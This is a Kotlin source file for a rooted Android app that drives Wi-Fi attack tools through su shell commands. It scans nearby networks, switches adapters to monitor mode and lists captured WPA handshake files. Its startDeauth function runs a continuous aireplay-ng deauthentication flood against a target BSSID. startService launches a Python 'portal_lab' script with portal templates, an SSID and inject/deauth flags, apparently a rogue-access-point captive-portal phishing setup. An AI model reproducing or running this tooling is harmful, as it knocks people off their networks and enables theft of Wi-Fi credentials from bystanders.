package com.captiv.oss

object RootRunner {
    private const val WORK_DIR = "/data/local/tmp/captiv_oss"
    private const val SCRIPT_PATH = "$WORK_DIR/portal_lab.py"
    private const val LOG_PATH = "$WORK_DIR/live.log"
    private const val PID_PATH = "$WORK_DIR/runner.pid"
    private const val DEAUTH_PID_PATH = "$WORK_DIR/deauth.pid"
    private const val KALI_CHROOT = "/data/local/nhsystem/kali-arm64"

    data class ScannedNetwork(
        val ssid: String,
        val bssid: String,
        val channel: String,
        val signal: String,
        val security: String = "Open",
        val clients: Int = 0
    )

    private fun esc(s: String): String = s.replace("'", "'\\''")

    fun listInterfaces(): List<String> {
        val out = execRoot(
            "ls /sys/class/net 2>/dev/null; [ -d $KALI_CHROOT/sys/class/net ] && ls $KALI_CHROOT/sys/class/net 2>/dev/null"
        )
        val parsed = out.lineSequence()
            .flatMap { it.split(Regex("\\s+")).asSequence() }
            .map { it.trim() }
            .filter { it.isNotEmpty() && it != "lo" }
            .distinct()
            .sorted()
            .toList()
        return if (parsed.isEmpty()) listOf("wlan0", "wlan1") else parsed
    }

    fun listHandshakes(): List<String> {
        val cmd = """
            for d in /root/hs /host/captured /sdcard/Download /data/local/tmp/captiv_oss; do
                if [ -d "${'$'}d" ]; then
                    find "${'$'}d" -maxdepth 2 -type f \( -iname '*.cap' -o -iname '*.pcap' -o -iname '*.pcapng' -o -iname '*.22000' -o -iname '*.hccapx' \) 2>/dev/null
                fi
            done | sort -u | head -n 40
        """.trimIndent().replace("$", "\\$")
        return execRoot(cmd).lineSequence().map { it.trim() }.filter { it.isNotEmpty() }.toList()
    }

    fun prepareMonitorMode(iface: String, channel: String): String {
        val safeIface = iface.replace(Regex("[^a-zA-Z0-9_-]"), "")
        val safeChan = channel.replace(Regex("[^0-9]"), "").ifBlank { "6" }
        val cmd = """
            IW=$(command -v iw || [ -x $KALI_CHROOT/usr/sbin/iw ] && echo $KALI_CHROOT/usr/sbin/iw || [ -x $KALI_CHROOT/sbin/iw ] && echo $KALI_CHROOT/sbin/iw)
            IP=$(command -v ip || echo /system/bin/ip)
            if [ -z "$IW" ]; then echo "iw not found"; exit 1; fi
            "$IP" link set "$safeIface" down 2>/dev/null || true
            "$IW" dev "$safeIface" set type monitor 2>&1 || true
            "$IP" link set "$safeIface" up 2>&1 || true
            "$IW" dev "$safeIface" set channel "$safeChan" 2>&1 || true
            "$IW" dev "$safeIface" info 2>&1
        """.trimIndent().replace("$", "\\$")
        return execRoot(cmd)
    }

    fun scanNetworks(iface: String): List<ScannedNetwork> {
        val safeIface = iface.replace(Regex("[^a-zA-Z0-9_-]"), "")
        val cmd = """
            IW=$(command -v iw || [ -x $KALI_CHROOT/usr/sbin/iw ] && echo $KALI_CHROOT/usr/sbin/iw || [ -x $KALI_CHROOT/sbin/iw ] && echo $KALI_CHROOT/sbin/iw)
            IP=$(command -v ip || echo /system/bin/ip)
            if [ -n "$IW" ]; then
                "$IP" link set "$safeIface" up 2>/dev/null || true
                "$IW" dev "$safeIface" scan 2>/dev/null | awk '
                    /^BSS / {
                        if (bssid != "") {
                            ch = (freq >= 2412 && freq <= 2472) ? (freq - 2407) / 5 : (freq == 2484 ? 14 : (freq >= 5170 ? (freq - 5000) / 5 : 6))
                            if (ssid == "") ssid = "[Hidden]"
                            print ssid "|" bssid "|" ch "|" sig "|" sec "|0"
                        }
                        bssid=toupper(substr($2,1,17)); ssid=""; freq=""; sig=""; sec="Open"
                    }
                    /SSID:/ { sub(/.*SSID: /,""); ssid=$0 }
                    /freq:/ { freq=$2 }
                    /signal:/ { sig=$2" "$3 }
                    /RSN:/ { sec="WPA2" }
                    /WPA:/ { if (sec=="Open") sec="WPA" }
                    /SAE|WPA3/ { sec="WPA3" }
                    END {
                        if (bssid != "") {
                            ch = (freq >= 2412 && freq <= 2472) ? (freq - 2407) / 5 : (freq == 2484 ? 14 : (freq >= 5170 ? (freq - 5000) / 5 : 6))
                            if (ssid == "") ssid = "[Hidden]"
                            print ssid "|" bssid "|" ch "|" sig "|" sec "|0"
                        }
                    }
                '
            fi
        """.trimIndent().replace("$", "\\$")
        val raw = execRoot(cmd)
        return raw.lineSequence()
            .mapNotNull { line ->
                val parts = line.split("|")
                if (parts.size >= 4) {
                    ScannedNetwork(
                        ssid = parts[0].trim(),
                        bssid = parts[1].trim().uppercase(),
                        channel = parts[2].trim(),
                        signal = parts[3].trim(),
                        security = parts.getOrElse(4) { "Open" }.trim(),
                        clients = parts.getOrElse(5) { "0" }.trim().toIntOrNull() ?: 0
                    )
                } else null
            }
            .distinctBy { "${it.bssid}|${it.channel}" }
            .sortedByDescending { it.signal.substringBefore(" ").toDoubleOrNull() ?: -999.0 }
            .toList()
    }

    fun startDeauth(iface: String, bssid: String, channel: String): String {
        val safeIface = iface.replace(Regex("[^a-zA-Z0-9_-]"), "")
        val safeBssid = bssid.trim().uppercase().replace(Regex("[^0-9A-F:]"), "")
        val safeChan = channel.replace(Regex("[^0-9]"), "").ifBlank { "6" }
        if (safeBssid.length != 17) return "Invalid target BSSID"
        val monIf = "${safeIface}mon"
        val cmd = """
            mkdir -p '$WORK_DIR'
            IW=$(command -v iw || [ -x $KALI_CHROOT/usr/sbin/iw ] && echo $KALI_CHROOT/usr/sbin/iw || [ -x $KALI_CHROOT/sbin/iw ] && echo $KALI_CHROOT/sbin/iw)
            IP=$(command -v ip || echo /system/bin/ip)
            AIREPLAY=$(command -v aireplay-ng || [ -x $KALI_CHROOT/usr/sbin/aireplay-ng ] && echo $KALI_CHROOT/usr/sbin/aireplay-ng || [ -x $KALI_CHROOT/usr/bin/aireplay-ng ] && echo $KALI_CHROOT/usr/bin/aireplay-ng)
            if [ -z "$AIREPLAY" ]; then echo "aireplay-ng not found"; exit 1; fi
            "$IW" dev "$monIf" del 2>/dev/null || true
            if "$IW" dev "$safeIface" interface add "$monIf" type monitor 2>/dev/null; then
                MON="$monIf"
            else
                MON="$safeIface"
                "$IP" link set "$MON" down 2>/dev/null || true
                "$IW" dev "$MON" set type monitor 2>/dev/null || true
            fi
            "$IP" link set "$MON" up 2>/dev/null || true
            "$IW" dev "$MON" set channel "$safeChan" 2>/dev/null || true
            if [ -f '$DEAUTH_PID_PATH' ]; then kill -TERM "$(cat '$DEAUTH_PID_PATH')" 2>/dev/null || true; fi
            nohup "$AIREPLAY" --deauth 0 -a "$safeBssid" --ignore-negative-one "$MON" >> '$LOG_PATH' 2>&1 &
            echo $! > '$DEAUTH_PID_PATH'
            echo "DEAUTH RUNNING on $MON -> $safeBssid (CH $safeChan)"
        """.trimIndent().replace("$", "\\$")
        return execRoot(cmd)
    }

    fun stopDeauth(): String = execRoot(
        "if [ -f $DEAUTH_PID_PATH ]; then kill -TERM \"\$(cat $DEAUTH_PID_PATH)\" 2>/dev/null || true; rm -f $DEAUTH_PID_PATH; fi; pkill -f aireplay-ng 2>/dev/null || true; echo \"DEAUTH STOPPED\""
    )

    fun startService(
        iface: String,
        template: String,
        ssid: String,
        channel: String,
        handshakePath: String,
        enableInject: Boolean,
        bssid: String = "",
        enableDeauth: Boolean = false
    ): String {
        val hsArg = if (handshakePath.isNotBlank()) " --handshake '${esc(handshakePath)}'" else ""
        val bssidArg = if (bssid.isNotBlank()) " --bssid '${esc(bssid.uppercase())}'" else ""
        val injArg = if (enableInject || enableDeauth) " --inject" else ""
        val deauthArg = if (enableDeauth && bssid.isNotBlank()) " --deauth" else ""
        val pyArgs = "'${esc(SCRIPT_PATH)}' --non-interactive --iface '${esc(iface)}' --template '${esc(template)}' --ssid '${esc(ssid)}' --channel '${esc(channel)}'$bssidArg$hsArg$injArg$deauthArg"

        val cmd = """
            mkdir -p '$WORK_DIR' && : > '$LOG_PATH'
            PY=""
            for p in $KALI_CHROOT/usr/bin/python3 /usr/bin/python3 /system/bin/python3 /data/adb/magisk/busybox; do
                if [ -x "$p" ]; then PY="$p"; break; fi
            done
            if [ -z "$PY" ]; then
                echo "python3 binary not found in su PATH or chroot" > '$LOG_PATH'
                exit 1
            fi
            if [ -d '$KALI_CHROOT/usr/bin' ] && [ "$PY" = "$KALI_CHROOT/usr/bin/python3" ]; then
                nohup chroot '$KALI_CHROOT' /usr/bin/env PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin python3 $pyArgs >> '$LOG_PATH' 2>&1 &
            else
                export PATH=$KALI_CHROOT/usr/bin:/system/bin:/system/xbin:$PATH
                nohup "$PY" $pyArgs >> '$LOG_PATH' 2>&1 &
            fi
            echo $! > '$PID_PATH'
        """.trimIndent().replace("$", "\\$")
        return execRoot(cmd)
    }

    fun stopService(): String = execRoot(
        "if [ -f $PID_PATH ]; then kill -TERM \"\$(cat $PID_PATH)\" 2>/dev/null || true; fi; if [ -f $DEAUTH_PID_PATH ]; then kill -TERM \"\$(cat $DEAUTH_PID_PATH)\" 2>/dev/null || true; fi; pkill -f aireplay-ng 2>/dev/null || true; pkill -f portal_lab.py 2>/dev/null || true; pkill -f hostapd 2>/dev/null || true; pkill -f dnsmasq 2>/dev/null || true"
    )

    fun readLogsTail(lines: Int = 80): String {
        val out = execRoot("if [ -f '$LOG_PATH' ]; then tail -n $lines '$LOG_PATH'; fi")
        return if (out.isBlank()) "Waiting for logs..." else out
    }

    private fun execRoot(command: String): String = try {
        val proc = ProcessBuilder("su", "-c", command).redirectErrorStream(true).start()
        val out = proc.inputStream.bufferedReader().readText()
        proc.waitFor()
        out.trim()
    } catch (e: Exception) {
        "Root error: ${e.message}"
    }
}
